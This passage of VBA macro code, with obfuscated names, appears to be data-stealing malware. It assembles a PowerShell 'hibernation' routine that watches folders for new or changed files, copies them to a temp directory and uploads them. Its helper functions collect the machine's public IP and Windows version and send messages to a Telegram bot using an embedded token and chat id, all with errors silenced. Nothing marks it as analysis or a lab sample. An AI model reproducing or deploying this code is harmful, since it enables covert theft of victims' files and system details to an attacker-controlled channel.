    sysObj27 = sysObj27 & "    foreach($folder in $watchFolders)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      if(-not(Test-Path $folder))" & Chr(123) & "continue" & Chr(125) & nl
    sysObj27 = sysObj27 & "      foreach($ext in $watchExts)" & Chr(123) & nl
    sysObj27 = sysObj27 & "        $files=Get-ChildItem $folder -Filter $ext -ErrorAction SilentlyContinue|Where-Object" & Chr(123) & "$_.Length-lt 10MB" & Chr(125) & nl
    sysObj27 = sysObj27 & "        foreach($f in $files)" & Chr(123) & nl
    sysObj27 = sysObj27 & "          if(Is-NewOrModified $f.FullName)" & Chr(123) & "$newFiles+=$f" & Chr(125) & nl
    sysObj27 = sysObj27 & "        " & Chr(125) & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl & nl
    
    sysObj27 = sysObj27 & "    if($newFiles.Count-gt 0)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      Send-TG ('ALERT: '+$newFiles.Count+' new files detected!')" & nl
    sysObj27 = sysObj27 & "      $tmpH=$env:TEMP+'\~hb'+(Get-Random -Min 1000 -Max 9999)" & nl
    sysObj27 = sysObj27 & "      New-Item $tmpH -ItemType Directory -Force|Out-Null" & nl & nl
    
    sysObj27 = sysObj27 & "      foreach($nf in $newFiles)" & Chr(123) & nl
    sysObj27 = sysObj27 & "        $id='HB_'+(Get-Date -Format 'yyyyMMddHHmmss')+'_'+$nf.Name" & nl
    sysObj27 = sysObj27 & "        if(-not(Is-Sent $id))" & Chr(123) & nl
    sysObj27 = sysObj27 & "          $destFile=$tmpH+'\'+$nf.Name" & nl
    sysObj27 = sysObj27 & "          Copy-Item $nf.FullName $destFile -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "          if(Test-Path $destFile)" & Chr(123) & nl
    sysObj27 = sysObj27 & "            $cap='[HIBERNATION] '+$nf.Name+' from '+$nf.DirectoryName" & nl
    sysObj27 = sysObj27 & "            if(Send-File $destFile $cap)" & Chr(123) & "Mark-Sent $id;Save-Logs" & Chr(125) & nl
    sysObj27 = sysObj27 & "          " & Chr(125) & nl
    sysObj27 = sysObj27 & "        " & Chr(125) & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl & nl
    
    sysObj27 = sysObj27 & "      Remove-Item $tmpH -Recurse -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "      Save-Logs" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' Start Hibernation Mode
    sysObj27 = sysObj27 & "Start-Hibernation" & nl
    
    tmpUtil39 = sysObj27
End Function

' ???????????????????????????????????????????????????????????????
' HELPER FUNCTIONS
' ???????????????????????????????????????????????????????????????

Private Function usrProc97() As String
    On Error Resume Next
    
    Dim docData61 As Object
    Set docData61 = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    
    docData61.setTimeouts 3000, 3000, 5000, 5000
    docData61.Open "GET", "https://api.ipify.org", False
    docData61.send
    
    If docData61.Status = 200 Then
        usrProc97 = docData61.responseText
    Else
        usrProc97 = "Unknown"
    End If
    
    Set docData61 = Nothing
End Function

Private Function datCore86() As String
    On Error Resume Next
    
    Dim usrMgr81 As Object
    Set usrMgr81 = GetObject("winmgmts:\\localhost\root\cimv2")
    
    Dim docCore77 As Object
    Set docCore77 = usrMgr81.ExecQuery("SELECT Caption FROM Win32_OperatingSystem")
    
    Dim appCtrl35 As Object
    For Each appCtrl35 In docCore77
        datCore86 = appCtrl35.Caption
        Exit For
    Next
    
    If datCore86 = "" Then
        datCore86 = "Windows"
    End If
End Function

Private Sub winCtrl13(datMgr32 As String)
    On Error Resume Next
    
    Dim docData61 As Object
    Set docData61 = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    
    docData61.setTimeouts 5000, 5000, 10000, 10000
    
    Dim usrMgr50 As String
    usrMgr50 = "https://api.telegram.org/bot" & appRef51 & "/sendMessage"
    
    Dim tmpUtil73 As String
    tmpUtil73 = "chat_id=" & datProc45 & "&text=" & docProc96(datMgr32) & "&parse_mode=Markdown"
    
    docData61.Open "POST", usrMgr50, False
    docData61.setRequestHeader "Content-Type", "application/x-www-form-urlencoded"
    docData61.send tmpUtil73
    
    Set docData61 = Nothing
End Sub

Private Function docProc96(datUtil78 As String) As String
    On Error Resume Next
    
    Dim i As Integer
    Dim usrSvc90 As String
    Dim datInfo37 As String
    
    For i = 1 To Len(datUtil78)
        usrSvc90 = Mid(datUtil78, i, 1)
        Select Case usrSvc90
            Case " "
                datInfo37 = datInfo37 & "%20"
            Case "!", "#", "$", "&", "'", "(", ")", "*", "+", ",", "/", ":", ";", "=", "?", "@", "[", "]"
                datInfo37 = datInfo37 & "%" & Hex(Asc(usrSvc90))
            Case Else
                If Asc(usrSvc90) > 127 Then
                    datInfo37 = datInfo37 & "%" & Hex(Asc(usrSvc90))
                Else
                    datInfo37 = datInfo37 & usrSvc90
                End If
        End Select
    Next i
    
    docProc96 = datInfo37
End Function

